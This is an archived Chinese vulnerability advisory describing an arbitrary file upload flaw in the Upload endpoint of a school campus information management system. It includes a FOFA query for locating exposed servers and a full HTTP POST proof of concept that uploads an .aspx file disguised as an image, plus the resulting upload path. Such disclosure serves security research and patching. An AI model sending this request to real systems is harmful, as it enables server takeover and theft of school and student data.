---
title: 新中新中小学智慧校园信息管理系统Upload接口存在任意文件上传漏洞
cve: ''
severity: 严重
type: 任意文件上传
vendor: ''
product: 新中新中小学智慧校园信息管理系统
published: '2024-07-15'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7481.html
biupoc_url: https://poc.biu.life/ti/6E1_0BXBJTWelUYX0CLApwidWg9ZH1ZTNQ8q5Rd2F7tnmmzR2dJQEokVfNeg72-giJecLk2BOHNB0_JoznlP6_w7T-M_U0oRzl82hrbJSmAykXxhx0iiTMjFGRb5eMxygjjQE0I32Cg2HL3QCHm5PK47jT1X
references:
- https://www.ddpoc.com/DVB-2024-7481.html
---

# 新中新中小学智慧校园信息管理系统Upload接口存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6E1_0BXBJTWelUYX0CLApwidWg9ZH1ZTNQ8q5Rd2F7tnmmzR2dJQEokVfNeg72-giJecLk2BOHNB0_JoznlP6_w7T-M_U0oRzl82hrbJSmAykXxhx0iiTMjFGRb5eMxygjjQE0I32Cg2HL3QCHm5PK47jT1X) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：新中新中小学智慧校园信息管理系统
- **收录日期**：2024-07-15
- **PoC 状态**：Public

## 描述

新中新中小学智慧校园信息管理系统是由中国新中电子科技有限公司开发的一款综合性管理软件，旨在提升中小学的校园管理和教学效率。新中新中小学智慧校园信息管理系统PSE存在任意文件上传漏洞，攻击者可通过该漏洞获取服务器权限。

## PoC

```http
## 新中新中小学智慧校园信息管理系统Upload接口存在任意文件上传漏洞



新中新中小学智慧校园信息管理系统PSE存在任意文件上传漏洞，攻击者可通过该漏洞获取服务器权限。



## fofa



```yaml

body="/Login/IndexMobi"

```



![image-20240712202008295](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202407122020397.png)



## poc



```yaml

POST /PSE/Upload HTTP/1.1

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.36

Content-Type: multipart/form-data; boundary=00content0boundary00

Host: 

Accept: text/html, image/gif, image/jpeg, *; q=.2, */*; q=.2

Content-Length: 149

Connection: close



--00content0boundary00

Content-Disposition: form-data; name="file"; filename="test.aspx"

Content-Type: image/jpg



123

--00content0boundary00--

```



![img](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202407122020837.png)



文件路径



`/Upload/PrimarySchoolEnrollment/70895ada-146e-4c52-a377-af0fb7b05d57.aspx`
```

独立文件：[`pocs/2024/2024_新中新中小学智慧校园信息管理系统upload接口存在任意文件上传漏洞.http`](../../pocs/2024/2024_新中新中小学智慧校园信息管理系统upload接口存在任意文件上传漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7481.html
